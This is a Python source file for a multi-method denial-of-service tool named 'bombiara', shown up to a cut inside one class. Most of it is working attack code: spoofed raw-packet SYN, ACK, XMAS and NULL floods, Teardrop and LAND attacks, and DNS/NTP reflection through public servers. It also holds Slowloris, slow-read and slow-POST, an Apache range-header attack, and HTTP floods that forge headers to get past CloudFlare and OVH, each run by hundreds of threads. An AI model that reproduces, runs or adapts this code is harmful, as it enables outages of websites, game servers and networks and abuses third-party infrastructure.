import socket
import random
import threading
import time
import os
import requests
from fake_useragent import UserAgent
import struct
import ssl
import sys
import shutil
import urllib3
import json
import zlib
import gzip
import base64
import binascii

# Wyłącz ostrzeżenia
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# -------------------- Global --------------------
active_tests = []
stop_flag = False
lock = threading.Lock()
prefix = "bombiara"
ua = UserAgent()
packets_counter = 0

# -------------------- Colors --------------------
RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
BLUE = "\033[94m"
MAGENTA = "\033[95m"
RESET = "\033[0m"

# -------------------- Methods --------------------
METHODS_L4 = {
    "udp": "[L4] UDP Flood",
    "tcp": "[L4] TCP Flood", 
    "syn": "[L4] SYN Flood",
    "ack": "[L4] ACK Flood",
    "mix": "[L4] UDP+TCP Mix",
    "lag": "[L4] Lag Packets",
    "vse": "[L4] Valve Source Engine",
    "hex": "[L4] Hex Flood",
    "std": "[L4] STD Flood",
    "frag": "[L4] Fragment Flood",
    "dns": "[L4] DNS Amplification",
    "ntp": "[L4] NTP Amplification",
    "mem": "[L4] Memcached",
    "char": "[L4] CharGen Flood",
    "icmp": "[L4] ICMP Flood",
    "gre": "[L4] GRE Flood",
    "teardrop": "[L4] Teardrop",
    "land": "[L4] LAND Attack",
    "xmas": "[L4] XMAS Flood",
    "null": "[L4] NULL Flood"
}

METHODS_L7 = {
    "http": "[L7] HTTP Flood",
    "https": "[L7] HTTPS Flood",
    "slowloris": "[L7] Slowloris",
    "ovh-bypass": "[L7] OVH Bypass",
    "cloudflare-bypass": "[L7] CloudFlare Bypass",
    "post": "[L7] POST Flood",
    "random": "[L7] Random Paths",
    "socket": "[L7] Socket Flood",
    "spoof": "[L7] IP Spoof",
    "xmlrpc": "[L7] XML-RPC Pingback",
    "wordpress": "[L7] WordPress Pingback",
    "slowread": "[L7] Slow Read",
    "apache": "[L7] Apache Killer",
    "goldeneye": "[L7] GoldenEye",
    "bypass": "[L7] Bypass Protection",
    "head": "[L7] HEAD Flood",
    "options": "[L7] OPTIONS Flood",
    "cookies": "[L7] Cookie Bomb",
    "socks": "[L7] SOCKS Proxy",
    "proxy": "[L7] Proxy Flood",
    "slowpost": "[L7] Slow POST",
    "pipelining": "[L7] HTTP Pipelining",
    "websocket": "[L7] WebSocket Flood",
    "http2": "[L7] HTTP/2 Flood",
    "browser": "[L7] Browser Simulator",
    "mobile": "[L7] Mobile Flood",
    "api": "[L7] API Flood",
    "xml": "[L7] XML Bomb",
    "json": "[L7] JSON Bomb"
}

METHODS_GAMES = {
    "minecraft": "[GAMES] Minecraft",
    "cs2": "[GAMES] CS2",
    "rust": "[GAMES] Rust",
    "valheim": "[GAMES] Valheim",
    "steam": "[GAMES] Steam",
    "fivem": "[GAMES] FiveM",
    "cod": "[GAMES] Call of Duty",
    "quake": "[GAMES] Quake",
    "apex": "[GAMES] Apex Legends",
    "fortnite": "[GAMES] Fortnite",
    "gtav": "[GAMES] GTA V",
    "ark": "[GAMES] ARK",
    "dayz": "[GAMES] DayZ",
    "unturned": "[GAMES] Unturned",
    "roblox": "[GAMES] Roblox",
    "rainbowsix": "[GAMES] Rainbow Six",
    "battlefield": "[GAMES] Battlefield",
    "amongus": "[GAMES] Among Us"
}

ALL_METHODS = {**METHODS_L4, **METHODS_L7, **METHODS_GAMES}

# -------------------- Advanced Test Classes --------------------
class TestThread(threading.Thread):
    def __init__(self, host, port, duration, threads=1):
        threading.Thread.__init__(self)
        self.host = host
        self.port = port
        self.duration = duration
        self.running = True
        try:
            self.ip = socket.gethostbyname(host)
        except:
            self.ip = host
        self.threads = threads
        self.packets_sent = 0
        
    def stop(self):
        self.running = False
        
    def run(self):
        end_time = time.time() + self.duration
        threads = []
        
        for _ in range(self.threads):
            t = threading.Thread(target=self.execute_test, args=(end_time,))
            t.daemon = True
            t.start()
            threads.append(t)
            
        for t in threads:
            t.join()

    def execute_test(self, end_time):
        while self.running and time.time() < end_time:
            try:
                self.attack()
                with lock:
                    global packets_counter
                    packets_counter += 1
            except Exception as e:
                if self.running:
                    time.sleep(0.1)

    def attack(self):
        raise NotImplementedError("Subclasses must implement this method")

# -------------------- L4 Attacks --------------------
class UDPFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=500)
        
    def attack(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        bytes = random._urandom(1024)
        sock.sendto(bytes, (self.ip, self.port))
        sock.close()

class TCPFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=500)
        
    def attack(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            sock.settimeout(1)
            sock.connect((self.ip, self.port))
            sock.send(random._urandom(1024))
        except:
            pass
        finally:
            sock.close()

class SYNFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        
        source_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        
        ip_header = struct.pack('!BBHHHBBH4s4s', 
                              0x45, 0, 40,
                              random.randint(1, 65535), 0,
                              64, socket.IPPROTO_TCP, 0,
                              socket.inet_aton(source_ip), socket.inet_aton(self.ip))
        
        tcp_header = struct.pack('!HHLLBBHHH', 
                               random.randint(1024, 65535), self.port,
                               random.randint(0, 4294967295), 0,
                               (5 << 4), 2,  # SYN flag
                               5840, 0,
                               0)
        
        packet = ip_header + tcp_header
        s.sendto(packet, (self.ip, 0))
        s.close()

class ACKFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        
        source_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        
        ip_header = struct.pack('!BBHHHBBH4s4s', 
                              0x45, 0, 40,
                              random.randint(1, 65535), 0,
                              64, socket.IPPROTO_TCP, 0,
                              socket.inet_aton(source_ip), socket.inet_aton(self.ip))
        
        tcp_header = struct.pack('!HHLLBBHHH', 
                               random.randint(1024, 65535), self.port,
                               random.randint(0, 4294967295), random.randint(0, 4294967295),
                               (5 << 4), 16,  # ACK flag
                               5840, 0,
                               0)
        
        packet = ip_header + tcp_header
        s.sendto(packet, (self.ip, 0))
        s.close()

class MixFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=250)
        
    def attack(self):
        # UDP
        sock_udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock_udp.sendto(random._urandom(1024), (self.ip, self.port))
        sock_udp.close()
        
        # TCP
        sock_tcp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            sock_tcp.settimeout(1)
            sock_tcp.connect((self.ip, self.port))
            sock_tcp.send(random._urandom(1024))
        except:
            pass
        finally:
            sock_tcp.close()

class LagPackets(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        payload = b'\x00' * random.randint(100, 1000) + b'\xff' * random.randint(100, 1000)
        
        if random.choice([True, False]):
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        else:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            try:
                sock.settimeout(1)
                sock.connect((self.ip, self.port))
                sock.send(payload)
            except:
                pass
            finally:
                sock.close()

class ICMPFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        packet = random._urandom(1024)
        sock.sendto(packet, (self.ip, 0))
        sock.close()

class DNSAmplification(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=100)
        
    def attack(self):
        dns_servers = ["8.8.8.8", "8.8.4.4", "1.1.1.1", "9.9.9.9"]
        domain = random.choice(["google.com", "youtube.com", "facebook.com"])
        
        dns_query = bytearray()
        dns_query += struct.pack("!H", random.randint(0, 65535))  # Transaction ID
        dns_query += struct.pack("!H", 0x0100)  # Flags
        dns_query += struct.pack("!H", 1)  # Questions
        dns_query += struct.pack("!H", 0)  # Answer RRs
        dns_query += struct.pack("!H", 0)  # Authority RRs
        dns_query += struct.pack("!H", 0)  # Additional RRs
        
        for part in domain.split('.'):
            dns_query += struct.pack("B", len(part))
            dns_query += part.encode()
        
        dns_query += struct.pack("B", 0)  # End of query
        dns_query += struct.pack("!H", 1)  # Query Type A
        dns_query += struct.pack("!H", 1)  # Query Class IN
        
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.sendto(bytes(dns_query), (random.choice(dns_servers), 53))
        sock.close()

class NTPAmplification(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=100)
        
    def attack(self):
        ntp_servers = ["pool.ntp.org", "time.nist.gov", "time.google.com"]
        
        ntp_query = bytearray()
        ntp_query += struct.pack("!B", 0x1b)  # LI, Version, Mode
        ntp_query += struct.pack("!B", 0)     # Stratum
        ntp_query += struct.pack("!B", 6)     # Poll
        ntp_query += struct.pack("!B", 0xec)   # Precision
        ntp_query += struct.pack("!8s", b"")   # Timestamp
        
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.sendto(bytes(ntp_query), (random.choice(ntp_servers), 123))
        sock.close()

class MemcachedFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=100)
        
    def attack(self):
        payload = b"\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n"
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.sendto(payload, (self.ip, 11211))
        sock.close()

class CharGenFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=100)
        
    def attack(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.sendto(b"\x00", (self.ip, 19))
        sock.close()

class GREFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=150)
        
    def attack(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_GRE)
            packet = random._urandom(1024)
            s.sendto(packet, (self.ip, 0))
            s.close()
        except:
            pass

class Teardrop(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=100)
        
    def attack(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_UDP)
            s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            
            # First fragment
            packet = self.create_fragment(0, random._urandom(36))
            s.sendto(packet, (self.ip, self.port))
            
            # Second fragment with overlapping offset
            packet = self.create_fragment(24, random._urandom(4))
            s.sendto(packet, (self.ip, self.port))
            
            s.close()
        except:
            pass
    
    def create_fragment(self, offset, payload):
        ip_header = struct.pack('!BBHHHBBH4s4s', 
                              0x45, 0, 20 + len(payload),
                              random.randint(1, 65535), (offset // 8) | 0x2000,
                              64, socket.IPPROTO_UDP, 0,
                              socket.inet_aton("127.0.0.1"), socket.inet_aton(self.ip))
        
        udp_header = struct.pack('!HHHH', 
                               random.randint(1, 65535), self.port,
                               8 + len(payload), 0)
        
        return ip_header + udp_header + payload

class LANDAttack(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=100)
        
    def attack(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            
            ip_header = struct.pack('!BBHHHBBH4s4s', 
                                  0x45, 0, 40,
                                  random.randint(1, 65535), 0,
                                  64, socket.IPPROTO_TCP, 0,
                                  socket.inet_aton(self.ip), socket.inet_aton(self.ip))
            
            tcp_header = struct.pack('!HHLLBBHHH', 
                                   self.port, self.port,
                                   random.randint(0, 4294967295), 0,
                                   (5 << 4), 2,  # SYN flag
                                   5840, 0,
                                   0)
            
            packet = ip_header + tcp_header
            s.sendto(packet, (self.ip, 0))
            s.close()
        except:
            pass

class XMASFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=100)
        
    def attack(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            
            source_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
            
            ip_header = struct.pack('!BBHHHBBH4s4s', 
                                  0x45, 0, 40,
                                  random.randint(1, 65535), 0,
                                  64, socket.IPPROTO_TCP, 0,
                                  socket.inet_aton(source_ip), socket.inet_aton(self.ip))
            
            tcp_header = struct.pack('!HHLLBBHHH', 
                                   random.randint(1024, 65535), self.port,
                                   random.randint(0, 4294967295), 0,
                                   (5 << 4), 0x29,  # FIN, URG, PSH flags
                                   5840, 0,
                                   0)
            
            packet = ip_header + tcp_header
            s.sendto(packet, (self.ip, 0))
            s.close()
        except:
            pass

class NULLFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=100)
        
    def attack(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            
            source_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
            
            ip_header = struct.pack('!BBHHHBBH4s4s', 
                                  0x45, 0, 40,
                                  random.randint(1, 65535), 0,
                                  64, socket.IPPROTO_TCP, 0,
                                  socket.inet_aton(source_ip), socket.inet_aton(self.ip))
            
            tcp_header = struct.pack('!HHLLBBHHH', 
                                   random.randint(1024, 65535), self.port,
                                   random.randint(0, 4294967295), 0,
                                   (5 << 4), 0,  # No flags
                                   5840, 0,
                                   0)
            
            packet = ip_header + tcp_header
            s.sendto(packet, (self.ip, 0))
            s.close()
        except:
            pass

# -------------------- L7 Attacks --------------------
class HTTPFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=500)
        
    def attack(self):
        headers = {
            'User-Agent': ua.random,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Connection': 'keep-alive',
            'Cache-Control': 'no-cache'
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "")
            requests.get(url, headers=headers, timeout=5, verify=False)
        except:
            pass

class HTTPSFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=500)
        
    def attack(self):
        headers = {
            'User-Agent': ua.random,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Connection': 'keep-alive',
            'Cache-Control': 'no-cache'
        }
        try:
            url = f"https://{self.host}" + (f":{self.port}" if self.port != 443 else "")
            requests.get(url, headers=headers, timeout=5, verify=False)
        except:
            pass

class Slowloris(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((self.ip, self.port))
            
            s.send(f"GET /?{random.randint(0, 2000)} HTTP/1.1\r\n".encode())
            s.send(f"Host: {self.host}\r\n".encode())
            s.send("User-Agent: Mozilla/5.0\r\n".encode())
            s.send("Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n".encode())
            s.send("Accept-Language: en-US,en;q=0.5\r\n".encode())
            s.send("Connection: keep-alive\r\n".encode())
            
            while self.running:
                s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode())
                time.sleep(15)
        except:
            try:
                s.close()
            except:
                pass

class OVHBypass(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        headers = {
            'User-Agent': ua.random,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Connection': 'keep-alive',
            'X-Forwarded-For': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
            'X-Real-IP': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
            'CF-Connecting-IP': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "")
            requests.get(url, headers=headers, timeout=5, verify=False)
        except:
            pass

class CloudFlareBypass(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'none',
            'Sec-Fetch-User': '?1',
            'Pragma': 'no-cache',
            'Cache-Control': 'no-cache',
            'TE': 'trailers'
        }
        try:
            url = f"https://{self.host}" + (f":{self.port}" if self.port != 443 else "")
            requests.get(url, headers=headers, timeout=5, verify=False)
        except:
            pass

class POSTFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        headers = {
            'User-Agent': ua.random,
            'Content-Type': 'application/x-www-form-urlencoded',
            'Connection': 'keep-alive'
        }
        data = {
            'param1': ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=100)),
            'param2': ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=100))
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "") + "/post"
            requests.post(url, headers=headers, data=data, timeout=5, verify=False)
        except:
            pass

class RandomPaths(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        paths = ['/', '/wp-admin', '/admin', '/login', '/api', '/search', '/images', '/css']
        headers = {
            'User-Agent': ua.random,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Connection': 'keep-alive'
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "") + random.choice(paths)
            requests.get(url, headers=headers, timeout=5, verify=False)
        except:
            pass

class SocketFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=500)
        
    def attack(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((self.ip, self.port))
            s.send(f"GET / HTTP/1.1\r\nHost: {self.host}\r\n\r\n".encode())
            time.sleep(0.5)
            s.close()
        except:
            pass

class IPSpoof(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        headers = {
            'User-Agent': ua.random,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Connection': 'keep-alive',
            'X-Forwarded-For': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
            'X-Real-IP': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
            'Client-IP': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "")
            requests.get(url, headers=headers, timeout=5, verify=False)
        except:
            pass

class XMLRPCPingback(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        headers = {
            'Content-Type': 'text/xml',
            'User-Agent': ua.random,
            'Connection': 'keep-alive'
        }
        data = f"""
        <?xml version="1.0" encoding="iso-8859-1"?>
        <methodCall>
          <methodName>pingback.ping</methodName>
          <params>
            <param><value><string>http://example.com/target</string></value></param>
            <param><value><string>http://{self.host}/</string></value></param>
          </params>
        </methodCall>
        """
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "") + "/xmlrpc.php"
            requests.post(url, headers=headers, data=data, timeout=5, verify=False)
        except:
            pass

class WordPressPingback(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        headers = {
            'User-Agent': ua.random,
            'Content-Type': 'application/x-www-form-urlencoded',
            'Connection': 'keep-alive'
        }
        data = {
            'ping': f"http://example.com/target,http://{self.host}/"
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "") + "/wp-trackback.php"
            requests.post(url, headers=headers, data=data, timeout=5, verify=False)
        except:
            pass

class SlowRead(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=100)
        
    def attack(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((self.ip, self.port))
            s.send(f"GET / HTTP/1.1\r\nHost: {self.host}\r\n".encode())
            s.send("Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n".encode())
            s.send("Accept-Language: en-US,en;q=0.5\r\n".encode())
            s.send("Connection: keep-alive\r\n".encode())
            
            while self.running:
                time.sleep(10)
                s.send("X-a: b\r\n".encode())
        except:
            try:
                s.close()
            except:
                pass

class ApacheKiller(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        headers = {
            'User-Agent': ua.random,
            'Range': 'bytes=0-,5-0,5-1,5-2,5-3,5-4',
            'Connection': 'keep-alive'
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "")
            requests.get(url, headers=headers, timeout=5, verify=False)
        except:
            pass

class GoldenEye(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        headers = {
            'User-Agent': ua.random,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Connection': 'keep-alive',
            'Cache-Control': 'no-cache',
            'Pragma': 'no-cache',
            'X-Requested-With': 'XMLHttpRequest'
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "") + "/" + ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=10))
            requests.get(url, headers=headers, timeout=5, verify=False)
        except:
            pass

class BypassProtection(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'none',
            'Sec-Fetch-User': '?1',
            'Pragma': 'no-cache',
            'Cache-Control': 'no-cache',
            'TE': 'trailers',
            'X-Forwarded-For': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
            'X-Real-IP': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
            'CF-Connecting-IP': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
            'True-Client-IP': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "")
            requests.get(url, headers=headers, timeout=5, verify=False)
        except:
            pass

class HEADFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        headers = {
            'User-Agent': ua.random,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Connection': 'keep-alive'
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "")
            requests.head(url, headers=headers, timeout=5, verify=False)
        except:
            pass

class OPTIONSFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        headers = {
            'User-Agent': ua.random,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Connection': 'keep-alive'
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "")
            requests.options(url, headers=headers, timeout=5, verify=False)
        except:
            pass

class CookieBomb(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        cookies = {}
        for i in range(50):
            cookies[f'cookie_{i}'] = ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=100))
        
        headers = {
            'User-Agent': ua.random,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Connection': 'keep-alive'
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "")
            requests.get(url, headers=headers, cookies=cookies, timeout=5, verify=False)
        except:
            pass

class SOCKSProxy(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        try:
            proxies = {
                'http': f'socks5://{self.ip}:{self.port}',
                'https': f'socks5://{self.ip}:{self.port}'
            }
            requests.get('http://example.com', proxies=proxies, timeout=5)
        except:
            pass

class ProxyFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        try:
            proxies = {
                'http': f'http://{self.ip}:{self.port}',
                'https': f'http://{self.ip}:{self.port}'
            }
            requests.get('http://example.com', proxies=proxies, timeout=5)
        except:
            pass

class SlowPOST(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((self.ip, self.port))
            
            s.send(f"POST / HTTP/1.1\r\nHost: {self.host}\r\n".encode())
            s.send("Content-Type: application/x-www-form-urlencoded\r\n".encode())
            s.send(f"Content-Length: {random.randint(100000, 1000000)}\r\n\r\n".encode())
            
            while self.running:
                s.send(random._urandom(1000))
                time.sleep(10)
        except:
            try:
                s.close()
            except:
                pass

class HTTPPipelining(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((self.ip, self.port))
            
            for _ in range(10):
                s.send(f"GET / HTTP/1.1\r\nHost: {self.host}\r\n\r\n".encode())
            
            time.sleep(0.5)
            s.close()
        except:
            pass

class WebSocketFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((self.ip, self.port))
            
            s.send(f"GET / HTTP/1.1\r\nHost: {self.host}\r\n".encode())
            s.send("Upgrade: websocket\r\n".encode())
            s.send("Connection: Upgrade\r\n".encode())
            s.send(f"Sec-WebSocket-Key: {base64.b64encode(os.urandom(16)).decode()}\r\n\r\n".encode())
            
            while self.running:
                s.send(random._urandom(100))
                time.sleep(1)
        except:
            try:
                s.close()
            except:
                pass

class HTTP2Flood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        try:
            import h2.connection
            import h2.events
            
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((self.ip, self.port))
            s.settimeout(5)
            
            conn = h2.connection.H2Connection()
            conn.initiate_connection()
            s.send(conn.data_to_send())
            
            headers = [
                (':method', 'GET'),
                (':path', '/'),
                (':authority', self.host),
                (':scheme', 'https'),
                ('user-agent', ua.random)
            ]
            
            conn.send_headers(1, headers, end_stream=False)
            s.send(conn.data_to_send())
            
            while self.running:
                time.sleep(0.1)
        except:
            try:
                s.close()
            except:
                pass

class BrowserSimulator(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
